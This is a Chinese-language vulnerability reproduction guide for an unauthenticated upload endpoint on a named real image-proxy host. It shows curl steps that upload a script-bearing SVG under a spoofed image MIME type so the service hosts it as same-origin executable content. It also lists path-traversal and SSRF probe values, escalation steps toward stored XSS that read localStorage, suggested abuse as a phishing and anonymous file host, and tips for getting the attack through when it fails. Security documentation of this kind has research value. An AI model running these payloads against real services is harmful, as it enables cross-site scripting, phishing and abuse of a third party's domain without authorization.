# 零鉴权图片代理 /api/upload：客户端声明 MIME 即白名单 → 含脚本 SVG 同源可执行回吐

## 0) 前置与入口定位
- 零账号 / 零 Cookie / 零 token / 不需要 Referer；出网能直连 HTTPS。
- **必须 `curl --noproxy '*'` 直连**：平台/本机 mitm 代理会改写 multipart 或造成 TLS 000，是本类目标第一假阴性来源。
- 入口通常不在页面 HTML 里，而在前端 bundle 的常量里。离线定位：
  ```bash
  # 在已保存的前端 JS 里搜上传常量
  grep -aoE 'https://[a-z0-9.-]+/api/(upload|proxy)[^"'"'"']*' index-*.js | sort -u
  # 本实例原文：const yo="https://<UPLOAD_HOST>/api/upload"
  ```
- 判活（可选）：`GET /api/proxy/image/<不存在的id>` → 404 `{"error":"图片不存在或已过期"}`，说明是自研对象存储型图床而非通用反代。

## 1) 三步最小复现

```bash
U=https://<UPLOAD_HOST>          # 本实例 imageproxy.zhongzhuan.chat
cd $(mktemp -d)
# 1.0 造样本：67B 合法 1×1 PNG（任选一张真图即可）
python3 - <<'PY'
import base64
open('t.png','wb').write(base64.b64decode(
 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='))
PY

# 1.1 基线：零鉴权上传 + 回读
curl -sS -k -4 --noproxy '*' -F 'file=@t.png;filename=t.png;type=image/png' "$U/api/upload"
# → 200 {"url":"$U/api/proxy/image/93ca32a536da1698ea979f183679af29.png","created":...}
curl -sS -k -4 --noproxy '*' -D - -o got.bin "$U/api/proxy/image/93ca32a536da1698ea979f183679af29.png"
# → 200；content-type: image/png；content-length 与本地一致；md5(got.bin)==本地 md5（不重编码）

# 1.2 主证：含脚本 SVG 以 image/svg+xml 声明上传
printf '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>' > p.svg   # 71B
curl -sS -k -4 --noproxy '*' -F 'file=@p.svg;filename=p.svg;type=image/svg+xml' "$U/api/upload"
# → 200 {"url":"$U/api/proxy/image/2887103321ba6477785e8e67ebf79580.jpg"}   ← 注意后缀是 .jpg

# 1.3 回读判据（决定性）
curl -sS -k -4 --noproxy '*' -D - "$U/api/proxy/image/2887103321ba6477785e8e67ebf79580.jpg"
# → 200
#   content-type: image/svg+xml          ← 取自存储时记录的原 MIME，与 URL 后缀无关
#   content-length: 71
#   cache-control: public, max-age=86400
#   access-control-allow-origin: *
#   （无 Content-Disposition / 无 Content-Security-Policy / 无 X-Content-Type-Options）
#   正文逐字节 = 上传的 SVG
```

判定成立的三条同时满足：**响应 200 且返回可访问 URL**、**回读 Content-Type 为 `image/svg+xml`**、**正文与上传字节完全一致且响应头无 CSP/nosniff/Content-Disposition**。浏览器直接导航该 URL 时按 SVG 渲染，`<script>` 在同源执行 → 运营方自有域名下的可执行载荷宿主 / 钓鱼页宿主 / 免费匿名图床。

## 2) 白名单判据 = 客户端声明的 Content-Type（无魔数校验）

同一份 63B **纯 HTML** 正文 `<!doctype html><html><body><h1>PROBE</h1></body></html>`，逐一声明不同 part 类型上传：

| part 声明 Content-Type | 结果 |
|---|---|
| `image/png` / `image/jpeg` / `image/webp` / `image/bmp` / `image/tiff` / `image/x-icon` / `image/gif` / `image/svg+xml` | 200，落盘并按声明选扩展名（svg+xml 落 `.jpg`） |
| `video/mp4` / `video/webm` / `video/quicktime` | 200，落盘 |
| `application/octet-stream` / `text/html` / `application/pdf` / `application/xml` | 400 `{"error":"只支持图片或视频文件，当前类型: <声明值>"}` |

结论：白名单只比对字符串，不读文件头、不重编码、不检查内容。任何 HTML/JS/SVG 字节都能以图片或视频名义落盘。

## 3) 写面边界（本轮实测，别超卖）
- **文件名完全不可控**：`filename=../../evil.png`、`..%2f..%2fevil.png`、`/var/www/html/evil.png`、`evil.php.png`、`evil.png.php`、`evil.PHP`、`EVIL.PNG` 全部 200，但返回 URL 恒为「内容 MD5 + 服务端按声明选定的扩展名」，与 filename 无关。
- 无路径穿越、无落地扩展名注入、无法覆盖已有对象（按内容寻址，同内容幂等同 URL）。
- 无目录列举入口。
- **无服务端出站原语（SSRF 原理不通，不是被墙）**：
  - `GET /api/proxy?url=http%3A%2F%2F127.0.0.1%3A888%2F`、`/api/proxy/image?url=...`、`/api/proxy/http%3A%2F%2F...` → nginx 原生 404 / 18B「404 page not found」（路由不存在）。
  - multipart 里传 `url=http://127.0.0.1:888/` 或 `file=http://127.0.0.1:888/` → 400 `{"error":"缺少文件或文件格式错误: http: no such file"}`（把参数当本地文件名打开，不做 URL 抓取）。
  - JSON 体 `{"url":...}/{"image":...}/{"base64":...}` → 400「request Content-Type isn't multipart/form-data」。
  - 取图路径 `%2e%2e%2f`、`..%2f`、`%2Fetc%2Fpasswd`、`{id}/..%2f..%2fetc/passwd` 全 404；`%00` 截断 → 400 Bad Request。

## 4) 定级与升级条件
- 定级 **medium**：缺陷真实且零门槛，但目前只证明「匿名可执行同源载荷**可托管**」。只有当站内其它页面/应用**同源引用**了该域的上传 URL（或该域与业务主站同 cookie 域/同源）时，才升级为存储型 XSS（high）。
- 升级验证方法：把武器 SVG 上传后，在主站前端 bundle / 用户资料页 / 客服聊天 / 富文本展示位里搜 `/api/proxy/image/`，若找到拼接渲染点，用 headless 浏览器打开确认脚本执行并读取 `document.domain`/localStorage。
- 同时可作为：品牌域钓鱼页宿主（HTML 以 image/png 托管虽不执行，但可作下载/跳转中转）、免费匿名图床、恶意文件名分发。

## 5) 失败时的常见原因
- **403 / 000 / multipart 被截断** → 走了代理。改 `--noproxy '*'`（必要时 `-4` 强制 IPv4）。
- **400「只支持图片或视频文件」** → part 的 `type=` 不在白名单，或 curl 把 `type=` 丢给了默认 `application/octet-stream`；必须在 `-F` 的同一个 part 里显式写 `;type=...`。
- **上传 200 但回读 404** → 必须原样使用响应体里的 `url`；路径名是内容 MD5，改后缀/猜路径都会 404。
- **回读是 `image/png` 而非 `image/svg+xml`** → 上传时声明写错（比如整个 form 的 Content-Type 或 filename 后缀），服务端只认 part 的 `Content-Type`。
- **浏览器里 SVG 不执行** → 多数情况是被 `Content-Disposition: attachment` 或 `X-Content-Type-Options: nosniff` 挡住；本服务两者都没有，若你环境里出现，说明换了实例或被 CDN 改写。